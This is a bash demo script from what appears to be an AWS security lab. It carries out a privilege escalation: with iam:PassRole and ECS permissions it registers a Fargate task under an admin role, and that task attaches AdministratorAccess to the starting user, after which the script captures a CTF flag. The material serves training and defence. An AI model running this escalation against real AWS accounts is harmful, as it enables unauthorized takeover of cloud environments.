#!/bin/bash

# Demo script for iam-passrole+ecs-createcluster+ecs-registertaskdefinition+ecs-createservice privilege escalation
# This scenario demonstrates how a user with ECS permissions can escalate to admin by creating
# a Fargate service with an admin role that modifies IAM permissions


# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a command before executing it
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER="pl-prod-ecs-001-to-admin-starting-user"
TARGET_ROLE_NAME="pl-prod-ecs-001-to-admin-target-role"
CLUSTER_NAME="pl-prod-ecs-001-attack-cluster"
TASK_FAMILY="pl-ecs-001-admin-escalation"
SERVICE_NAME="pl-prod-ecs-001-attack-service"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}ECS Service PassRole Privilege Escalation Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve credentials and region from Terraform grouped outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

# Get the module output using the grouped output pattern
MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.single_account_privesc_one_hop_to_admin_ecs_001_iam_passrole_ecs_createcluster_ecs_registertaskdefinition_ecs_createservice.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

# Extract credentials from the grouped output
STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract credentials from terraform output${NC}"
    exit 1
fi

# Extract readonly credentials for observation/polling steps
READONLY_ACCESS_KEY=$(terraform output -raw prod_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw prod_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

# Get region
AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

echo "Retrieved access key for: $STARTING_USER"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "ReadOnly Key ID: ${READONLY_ACCESS_KEY:0:10}..."
echo "Region: $AWS_REGION"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Navigate back to scenario directory
cd - > /dev/null

# Credential switching helpers
use_starting_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}

# Source demo permissions library for validation restriction
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../../../scripts/lib/demo_permissions.sh"

# Restrict helpful permissions during validation run
restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
setup_demo_restriction_trap "$SCRIPT_DIR/scenario.yaml"

# [EXPLOIT] Step 2: Verify starting user identity
echo -e "${YELLOW}Step 2: Configuring AWS CLI with starting user credentials${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity${NC}\n"

# [OBSERVATION] Step 3: Get account ID
echo -e "${YELLOW}Step 3: Getting account ID${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
show_cmd "ReadOnly" "aws sts get-caller-identity --query 'Account' --output text"
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Account ID: $ACCOUNT_ID"
echo -e "${GREEN}✓ Retrieved account ID${NC}\n"

# [EXPLOIT] Step 4: Confirm starting principal cannot read the SSM flag
echo -e "${YELLOW}Step 4: Confirming starting principal cannot read SSM flag (expect AccessDenied)${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Attempting to read the CTF flag (should fail — starting principal has no ssm:GetParameter)..."
FLAG_PARAM_NAME="/pathfinding-labs/flags/ecs-001-to-admin"
show_cmd "Attacker" "aws ssm get-parameter --name $FLAG_PARAM_NAME --region $AWS_REGION"
PROVE_CANT_OUTPUT=$(aws ssm get-parameter --name "$FLAG_PARAM_NAME" --region "$AWS_REGION" 2>&1 || true)
echo "$PROVE_CANT_OUTPUT"
if echo "$PROVE_CANT_OUTPUT" | grep -q "AccessDenied\|is not authorized"; then
    echo -e "${GREEN}✓ Confirmed: Cannot read the CTF flag without escalating (as expected)${NC}"
else
    echo -e "${RED}ERROR: Starting principal read the SSM flag without escalating.${NC}"
    echo -e "${RED}Remove ssm:GetParameter from the starting principal's Terraform IAM policy.${NC}"
    exit 1
fi
echo ""

# [EXPLOIT] Step 5: Create ECS cluster
echo -e "${YELLOW}Step 5: Creating ECS cluster${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Cluster name: $CLUSTER_NAME"

show_attack_cmd "Attacker" "aws ecs create-cluster --region $AWS_REGION --cluster-name $CLUSTER_NAME --output json"
aws ecs create-cluster \
    --region $AWS_REGION \
    --cluster-name $CLUSTER_NAME \
    --output json > /dev/null

echo -e "${GREEN}✓ Successfully created ECS cluster${NC}\n"

# [OBSERVATION] Step 6: Get VPC and subnet for network configuration
echo -e "${YELLOW}Step 6: Getting network configuration for Fargate${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

# Discover the custom network deployed by the lab environment.
show_cmd "ReadOnly" "aws ec2 describe-vpcs --region \"$AWS_REGION\" --filters \"Name=tag:Name,Values=pathfinding\" \"Name=is-default,Values=false\" --query 'Vpcs[].VpcId' --output text"
LAB_VPC=$(aws ec2 describe-vpcs --region "$AWS_REGION" \
  --filters "Name=tag:Name,Values=pathfinding" "Name=is-default,Values=false" \
  --query 'Vpcs[].VpcId' --output text) || exit 1

if [[ ! "$LAB_VPC" =~ ^vpc-[0-9a-f]+$ ]]; then
  echo "Expected exactly one custom pathfinding VPC. Check the account, region, and lab environment deployment." >&2
  exit 1
fi

show_cmd "ReadOnly" "aws ec2 describe-subnets --region \"$AWS_REGION\" --filters \"Name=vpc-id,Values=$LAB_VPC\" \"Name=tag:Name,Values=pathfinding Operational Subnet 1\" \"Name=map-public-ip-on-launch,Values=true\" --query 'Subnets[].SubnetId' --output text"
SUBNET_1=$(aws ec2 describe-subnets --region "$AWS_REGION" \
  --filters "Name=vpc-id,Values=$LAB_VPC" \
    "Name=tag:Name,Values=pathfinding Operational Subnet 1" \
    "Name=map-public-ip-on-launch,Values=true" \
  --query 'Subnets[].SubnetId' --output text) || exit 1

if [[ ! "$SUBNET_1" =~ ^subnet-[0-9a-f]+$ ]]; then
  echo "Expected exactly one public Pathfinding Operational Subnet 1 in $LAB_VPC." >&2
  exit 1
fi

show_cmd "ReadOnly" "aws ec2 describe-subnets --region \"$AWS_REGION\" --filters \"Name=vpc-id,Values=$LAB_VPC\" \"Name=tag:Name,Values=pathfinding Operational Subnet 2\" \"Name=map-public-ip-on-launch,Values=true\" --query 'Subnets[].SubnetId' --output text"
SUBNET_2=$(aws ec2 describe-subnets --region "$AWS_REGION" \
  --filters "Name=vpc-id,Values=$LAB_VPC" \
    "Name=tag:Name,Values=pathfinding Operational Subnet 2" \
    "Name=map-public-ip-on-launch,Values=true" \
  --query 'Subnets[].SubnetId' --output text) || exit 1

if [[ ! "$SUBNET_2" =~ ^subnet-[0-9a-f]+$ ]]; then
  echo "Expected exactly one public Pathfinding Operational Subnet 2 in $LAB_VPC." >&2
  exit 1
fi

echo "Pathfinding VPC: $LAB_VPC"
echo "Public subnets: $SUBNET_1, $SUBNET_2"
echo -e "${GREEN}✓ Retrieved network configuration${NC}\n"

# [EXPLOIT] Step 7: Register task definition with admin role
echo -e "${YELLOW}Step 7: Registering task definition with admin role${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
TARGET_ROLE_ARN="arn:aws:iam::$ACCOUNT_ID:role/$TARGET_ROLE_NAME"
echo "Target role ARN: $TARGET_ROLE_ARN"
echo "This task will attach AdministratorAccess to the starting user"

# Create task definition JSON
TASK_DEFINITION=$(cat <<EOF
{
  "family": "$TASK_FAMILY",
  "taskRoleArn": "$TARGET_ROLE_ARN",
  "executionRoleArn": "$TARGET_ROLE_ARN",
  "networkMode": "awsvpc",
  "requiresCompatibilities": ["FARGATE"],
  "cpu": "256",
  "memory": "512",
  "containerDefinitions": [
    {
      "name": "escalation-container",
      "image": "public.ecr.aws/docker/library/alpine:latest",
      "essential": true,
      "command": [
        "sh",
        "-c",
        "apk add --no-cache aws-cli && aws iam attach-user-policy --user-name $STARTING_USER --policy-arn arn:aws:iam::aws:policy/AdministratorAccess && echo 'Admin policy attached successfully' && sleep 10"
      ],
      "logConfiguration": {
        "logDriver": "awslogs",
        "options": {
          "awslogs-region": "$AWS_REGION",
          "awslogs-group": "/ecs/pl-ecs-001-escalation",
          "awslogs-stream-prefix": "ecs",
          "awslogs-create-group": "true"
        }
      }
    }
  ]
}
EOF
)

# Register the task definition
show_attack_cmd "Attacker" "aws ecs register-task-definition --region $AWS_REGION --cli-input-json \"...\""
TASK_DEF_ARN=$(aws ecs register-task-definition \
    --region $AWS_REGION \
    --cli-input-json "$TASK_DEFINITION" \
    --query 'taskDefinition.taskDefinitionArn' \
    --output text)

echo "Registered task definition: $TASK_DEF_ARN"
echo -e "${GREEN}✓ Successfully registered task definition (PassRole executed)${NC}\n"

# [EXPLOIT] Step 8: Create ECS service on Fargate
echo -e "${YELLOW}Step 8: Creating ECS service on Fargate${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Service name: $SERVICE_NAME"

# Create service configuration
SERVICE_CONFIG=$(cat <<EOF
{
  "cluster": "$CLUSTER_NAME",
  "serviceName": "$SERVICE_NAME",
  "taskDefinition": "$TASK_FAMILY",
  "desiredCount": 1,
  "launchType": "FARGATE",
  "networkConfiguration": {
    "awsvpcConfiguration": {
      "subnets": ["$SUBNET_1", "$SUBNET_2"],
      "assignPublicIp": "ENABLED"
    }
  }
}
EOF
)

show_attack_cmd "Attacker" "aws ecs create-service --region $AWS_REGION --cli-input-json \"...\""

# First-use SLR race: ECS auto-creates AWSServiceRoleForECS when this account's
# first ECS API is called (our CreateCluster above). CreateService can fire before
# the just-created role is assumable and fail with "Unable to assume the service linked
# role" — not a permission problem. The role settles within seconds, so wait and retry.
CREATE_SERVICE_RESULT=""
for SLR_RETRY in 1 2 3; do
    CREATE_SERVICE_RESULT=$(aws ecs create-service \
        --region $AWS_REGION \
        --cli-input-json "$SERVICE_CONFIG" \
        --output json 2>&1)

    # Success: the response carries the created service
    if echo "$CREATE_SERVICE_RESULT" | jq -e '.service.clusterArn' >/dev/null 2>&1; then
        break
    fi

    if echo "$CREATE_SERVICE_RESULT" | grep -q "Unable to assume the service linked role"; then
        if [ $SLR_RETRY -lt 3 ]; then
            echo -e "${YELLOW}ECS service-linked role still propagating (first-use auto-creation race) — retry $SLR_RETRY/2 after 15s...${NC}"
            sleep 15
            continue
        fi
    fi
    break

done

if echo "$CREATE_SERVICE_RESULT" | jq -e '.service.clusterArn' >/dev/null 2>&1; then
    echo -e "${GREEN}✓ Successfully created ECS service${NC}\n"
else
    echo -e "${RED}Error: Failed to create ECS service${NC}"
    echo "$CREATE_SERVICE_RESULT"
    exit 1
fi

# [OBSERVATION] Step 9: Wait for service to become ACTIVE and have running tasks
echo -e "${YELLOW}Step 9: Waiting for service to become active and launch task${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "This may take 60-90 seconds..."

MAX_WAIT=180
ELAPSED=0
SERVICE_ACTIVE=false

while [ $ELAPSED -lt $MAX_WAIT ]; do
    show_cmd "ReadOnly" "aws ecs describe-services --region $AWS_REGION --cluster $CLUSTER_NAME --services $SERVICE_NAME --query 'services[0]' --output json"
    SERVICE_INFO=$(aws ecs describe-services \
        --region $AWS_REGION \
        --cluster $CLUSTER_NAME \
        --services $SERVICE_NAME \
        --query 'services[0]' \
        --output json)

    SERVICE_STATUS=$(echo $SERVICE_INFO | jq -r '.status')
    RUNNING_COUNT=$(echo $SERVICE_INFO | jq -r '.runningCount')

    # Use AND logic to check both conditions
    if [ "$SERVICE_STATUS" == "ACTIVE" ] && [ "$RUNNING_COUNT" -gt 0 ]; then
        SERVICE_ACTIVE=true
        echo -e "${GREEN}✓ Service is ACTIVE with running tasks${NC}"
        break
    fi

    echo "  Status: $SERVICE_STATUS, Running tasks: $RUNNING_COUNT (waiting...)"
    sleep 10
    ELAPSED=$((ELAPSED + 10))
done

if [ "$SERVICE_ACTIVE" = false ]; then
    echo -e "${RED}Service did not become active within timeout${NC}"
    exit 1
fi
echo ""

# [OBSERVATION] Step 10: Wait for task to complete (reach STOPPED status)
echo -e "${YELLOW}Step 10: Waiting for task to complete its work${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Monitoring task status..."

MAX_TASK_WAIT=120
TASK_ELAPSED=0
TASK_COMPLETED=false

while [ $TASK_ELAPSED -lt $MAX_TASK_WAIT ]; do
    # Get the task ARN
    show_cmd "ReadOnly" "aws ecs list-tasks --region $AWS_REGION --cluster $CLUSTER_NAME --service-name $SERVICE_NAME --query 'taskArns[0]' --output text"
    TASK_ARN=$(aws ecs list-tasks \
        --region $AWS_REGION \
        --cluster $CLUSTER_NAME \
        --service-name $SERVICE_NAME \
        --query 'taskArns[0]' \
        --output text)

    if [ "$TASK_ARN" != "None" ] && [ -n "$TASK_ARN" ]; then
        show_cmd "ReadOnly" "aws ecs describe-tasks --region $AWS_REGION --cluster $CLUSTER_NAME --tasks $TASK_ARN --query 'tasks[0].lastStatus' --output text"
        TASK_STATUS=$(aws ecs describe-tasks \
            --region $AWS_REGION \
            --cluster $CLUSTER_NAME \
            --tasks $TASK_ARN \
            --query 'tasks[0].lastStatus' \
            --output text)

        echo "  Task status: $TASK_STATUS"

        if [ "$TASK_STATUS" == "STOPPED" ]; then
            TASK_COMPLETED=true
            echo -e "${GREEN}✓ Task completed successfully${NC}"
            break
        fi
    fi

    sleep 10
    TASK_ELAPSED=$((TASK_ELAPSED + 10))
done

if [ "$TASK_COMPLETED" = false ]; then
    echo -e "${YELLOW}⚠ Task did not complete within timeout, but may have succeeded${NC}"
fi
echo ""

# Step 11: Wait for IAM policy propagation
echo -e "${YELLOW}Step 11: Waiting for IAM policy to propagate${NC}"
echo "Waiting 15 seconds for policy changes to take effect..."
sleep 15
echo -e "${GREEN}✓ Policy propagated${NC}\n"

# [OBSERVATION] Step 12: Verify administrator access
echo -e "${YELLOW}Step 12: Verifying administrator access${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo ""

# [EXPLOIT] Step 13: Capture the CTF flag
# The starting user now has AdministratorAccess attached, which grants ssm:GetParameter
# implicitly. Use those credentials to read the scenario flag from SSM Parameter Store.
use_starting_creds
echo -e "${YELLOW}Step 13: Capturing CTF flag from SSM Parameter Store${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/ecs-001-to-admin"
show_attack_cmd "Attacker (now admin)" "aws ssm get-parameter --name $FLAG_PARAM_NAME --query 'Parameter.Value' --output text"
FLAG_VALUE=$(aws ssm get-parameter --region "$AWS_REGION" --name "$FLAG_PARAM_NAME" --query 'Parameter.Value' --output text 2>/dev/null)

if [ -n "$FLAG_VALUE" ] && [ "$FLAG_VALUE" != "None" ]; then
    echo -e "${GREEN}✓ Flag captured: ${FLAG_VALUE}${NC}"
else
    echo -e "${RED}✗ Failed to read flag from $FLAG_PARAM_NAME${NC}"
    exit 1
fi
echo ""

# Restore helpful permissions for manual exploration
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

# Final summary
echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER (with ECS permissions)"
echo "2. Created ECS cluster: $CLUSTER_NAME"
echo "3. Registered task definition with admin role: $TARGET_ROLE_NAME"
echo "4. Created Fargate service that launched privileged task"
echo "5. Task attached AdministratorAccess policy to starting user"
echo "6. Achieved: Full administrator access"
echo "7. Captured CTF flag from SSM Parameter Store: $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_USER → (CreateCluster) → $CLUSTER_NAME"
echo "  → (RegisterTaskDefinition + PassRole) → Task with $TARGET_ROLE_NAME"
echo "  → (CreateService) → Task attaches admin policy → Admin"
echo "  → (ssm:GetParameter) → CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- ECS cluster: $CLUSTER_NAME"
echo "- ECS service: $SERVICE_NAME"
echo "- Task definition: $TASK_FAMILY"
echo "- AdministratorAccess policy attached to: $STARTING_USER"

echo -e "\n${RED}⚠ Warning: The starting user now has admin privileges!${NC}"
echo -e "${YELLOW}To clean up and restore the original state:${NC}"
echo "  run plabs cleanup or use the plabs TUI/CLI"
echo ""

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
